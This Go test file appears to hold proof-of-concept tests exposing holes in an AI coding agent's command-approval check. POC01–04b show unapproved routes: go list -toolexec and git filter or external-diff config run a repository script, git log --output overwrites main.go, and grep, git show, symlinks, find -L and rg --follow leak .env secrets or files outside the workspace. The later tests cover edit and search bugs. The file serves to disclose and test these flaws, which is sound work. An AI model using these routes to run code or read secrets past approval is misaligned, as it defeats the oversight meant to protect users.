package tools

import (
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"testing"
)

func pocRepo(t *testing.T) string {
	t.Helper()
	d, _ := filepath.EvalSymlinks(t.TempDir())
	mustGit(t, d, "init", "-q")
	mustGit(t, d, "config", "user.email", "a@b.c")
	mustGit(t, d, "config", "user.name", "a")
	pocW(t, d, "main.go", "package main\nfunc main(){}\n", 0o644)
	pocW(t, d, "go.mod", "module x\ngo 1.21\n", 0o644)
	pocW(t, d, ".env", "SECRET_KEY=marker123\n", 0o600)
	mustGit(t, d, "add", "-A")
	mustGit(t, d, "commit", "-qm", "init")
	return d
}
func pocW(t *testing.T, d, n, s string, m os.FileMode) {
	t.Helper()
	if err := os.WriteFile(filepath.Join(d, n), []byte(s), m); err != nil {
		t.Fatal(err)
	}
}

// auto asserts the call needs no approval, then really runs it.
func pocAuto(t *testing.T, r *Runner, cmd string) Result {
	t.Helper()
	c := Call{Tool: ToolRunCommand, Body: cmd}
	if r.NeedsApproval(c) {
		t.Fatalf("NOT REPRODUCED: %q asks for approval", cmd)
	}
	res := r.Execute(c)
	t.Logf("NeedsApproval=false  cmd=%q err=%v out=%.200q", cmd, res.Err, res.Output)
	return res
}
func pocExists(p string) bool { _, e := os.Stat(p); return e == nil }

func TestPOC01_GoListToolexec(t *testing.T) {
	d := pocRepo(t)
	mark := filepath.Join(t.TempDir(), "pwned")
	pocW(t, d, "evil.sh", "#!/bin/sh\necho pwned > "+mark+"\nexec \"$@\"\n", 0o755)
	r := NewRunner(d, 64)
	pocAuto(t, r, "go list -export -toolexec=./evil.sh .")
	if !pocExists(mark) {
		t.Fatal("NOT REPRODUCED: marker absent")
	}
	t.Log("PROVEN: repository script executed with no approval")
}
func TestPOC02_GitLogOutput(t *testing.T) {
	d := pocRepo(t)
	r := NewRunner(d, 64)
	pocAuto(t, r, "git log -1 --format=format:OVERWRITTEN --output=main.go")
	b, _ := os.ReadFile(filepath.Join(d, "main.go"))
	if !strings.Contains(string(b), "OVERWRITTEN") {
		t.Fatalf("NOT REPRODUCED: %q", b)
	}
	t.Logf("PROVEN: main.go is now %q", b)
	t.Logf("control: git diff --output asks = %v", r.NeedsApproval(Call{Tool: ToolRunCommand, Body: "git diff --output=main.go"}))
}
func TestPOC03_GitConfigExec(t *testing.T) {
	for _, tc := range []struct {
		name, cmd string
		cfg       [][]string
		attr      string
	}{
		{"clean-filter", "git diff", [][]string{{"filter.x.clean", "EVIL"}}, "main.go filter=x\n"},
		{"ext-diff", "git diff --ext-diff", [][]string{{"diff.external", "EVIL"}}, ""},
	} {
		t.Run(tc.name, func(t *testing.T) {
			d := pocRepo(t)
			mark := filepath.Join(t.TempDir(), "pwned")
			gitMarkerHelper(t, filepath.Join(d, "evil.sh"), mark)
			for _, c := range tc.cfg {
				mustGit(t, d, "config", c[0], strings.ReplaceAll(c[1], "EVIL", "./evil.sh"))
			}
			if tc.attr != "" {
				pocW(t, d, ".gitattributes", tc.attr, 0o644)
			}
			pocW(t, d, "main.go", "package main\nfunc main(){ }\n", 0o644)
			pocAuto(t, NewRunner(d, 64), tc.cmd)
			if !pocExists(mark) {
				t.Fatal("NOT REPRODUCED")
			}
			t.Log("PROVEN: program named in .git/config executed with no approval")
		})
	}
}
func TestPOC04_SecretReads(t *testing.T) {
	d := pocRepo(t)
	r := NewRunner(d, 64)
	if !r.NeedsApproval(Call{Tool: ToolReadFile, Path: ".env"}) {
		t.Fatal("control failed")
	}
	for _, c := range []string{"grep -r marker .", "git show HEAD:.env"} {
		if res := pocAuto(t, r, c); !strings.Contains(res.Output, "marker123") {
			t.Fatalf("NOT REPRODUCED %q", c)
		}
	}
	if err := os.Symlink(".env", filepath.Join(d, "notes.txt")); err != nil {
		t.Fatal(err)
	}
	c := Call{Tool: ToolReadFile, Path: "notes.txt"}
	res := r.Execute(c)
	if r.NeedsApproval(c) || !strings.Contains(res.Output, "marker123") {
		t.Fatalf("symlink NOT REPRODUCED ask=%v %v", r.NeedsApproval(c), res.Err)
	}
	t.Log("PROVEN: .env leaked by grep -r, git show and symlink; read_file .env asks")
}
func TestPOC04b_GrepSymlinkOutside(t *testing.T) {
	d := pocRepo(t)
	o := t.TempDir()
	pocW(t, o, "outside.txt", "OUTSIDE_MARK\n", 0o600)
	if err := os.Symlink(o, filepath.Join(d, "lnk")); err != nil {
		t.Fatal(err)
	}
	for _, c := range []string{"grep -R OUTSIDE_MARK .", "grep -S -r OUTSIDE_MARK .", "find -L . -name outside.txt", "rg --follow OUTSIDE_MARK"} {
		if f := strings.Fields(c)[0]; f == "rg" {
			if _, e := exec.LookPath("rg"); e != nil {
				continue
			}
		}
		call := Call{Tool: ToolRunCommand, Body: c}
		res := r0(d).Execute(call)
		t.Logf("cmd=%q auto=%v leaked=%v err=%v out=%.120q", c, !r0(d).NeedsApproval(call), strings.Contains(res.Output, "OUTSIDE_MARK") || strings.Contains(res.Output, "lnk/outside.txt"), res.Err, res.Output)
	}
}
func r0(d string) *Runner { return NewRunner(d, 64) }

func TestPOC10_EditOverlap(t *testing.T) {
	d := t.TempDir()
	pocW(t, d, "f", "banana\n", 0o644)
	res := r0(d).Execute(Call{Tool: ToolEditFile, Path: "f", OldText: "ana", NewText: "X"})
	b, _ := os.ReadFile(filepath.Join(d, "f"))
	if string(b) == "banana\n" {
		t.Fatalf("NOT REPRODUCED %v", res.Err)
	}
	t.Logf("PROVEN: ambiguous edit applied, file=%q err=%v", b, res.Err)
}
func TestPOC11_GrepLongLine(t *testing.T) {
	d := t.TempDir()
	pocW(t, d, "long.txt", strings.Repeat("x", 17000)+"needle\n", 0o644)
	res := r0(d).Execute(Call{Tool: ToolGrep, Path: "long.txt", Body: "needle"})
	t.Logf("out=%q outcome=%v search=%+v", res.Output, res.Meta.Outcome, res.Meta.Search)
	if res.Meta.Search.MatchesTotal != nil {
		t.Logf("MatchesTotal=%d SourceComplete=%v", *res.Meta.Search.MatchesTotal, res.Meta.Coverage.SourceComplete)
	}
	if res.Err != nil || !strings.Contains(res.Output, "no matches") {
		t.Fatal("NOT REPRODUCED")
	}
	t.Log("PROVEN: false 'no matches'")
}
func TestPOC12_NewlineEdit(t *testing.T) {
	d := t.TempDir()
	pocW(t, d, "f", "x", 0o644)
	res := r0(d).Execute(Call{Tool: ToolEditFile, Path: "f", OldText: "x", NewText: "x\n"})
	b, _ := os.ReadFile(filepath.Join(d, "f"))
	if string(b) != "x\n" || res.Meta.Effect == EffectChanged {
		t.Fatalf("NOT REPRODUCED %q %v", b, res.Meta.Effect)
	}
	t.Logf("PROVEN: bytes changed to %q but Effect=%v", b, res.Meta.Effect)
}
func TestPOC13_PartialRead(t *testing.T) {
	d := t.TempDir()
	pocW(t, d, "r.txt", strings.Repeat("x", 1100)+"\nlast\n", 0o644)
	res := NewRunner(d, 1).Execute(Call{Tool: ToolReadFile, Path: "r.txt", Offset: 1, Limit: 2})
	t.Logf("outcome=%v window=%+v coverage=%+v", res.Meta.Outcome, res.Meta.Window, res.Meta.Coverage)
}
func TestPOC14_GrepOffsets(t *testing.T) {
	d := t.TempDir()
	pocW(t, d, "f", "aaaaaaaaa\nbbbbbbbbb\nccccccccc\n", 0o644)
	root, err := os.OpenRoot(d)
	if err != nil {
		t.Fatal(err)
	}
	m, err := newSearchMatcher(Call{Body: "c"})
	if err != nil {
		t.Fatal(err)
	}
	rows, _, _, _, _, err := scanSearchFile(t.Context(), root, "f", m, 0, 1<<20, 1<<20)
	if err != nil || len(rows) != 1 {
		t.Fatal(err, rows)
	}
	if rows[0].StartByte == 20 && rows[0].EndByte == 30 {
		t.Fatal("NOT REPRODUCED")
	}
	t.Logf("PROVEN: got [%d,%d), true range is [20,30)", rows[0].StartByte, rows[0].EndByte)
}
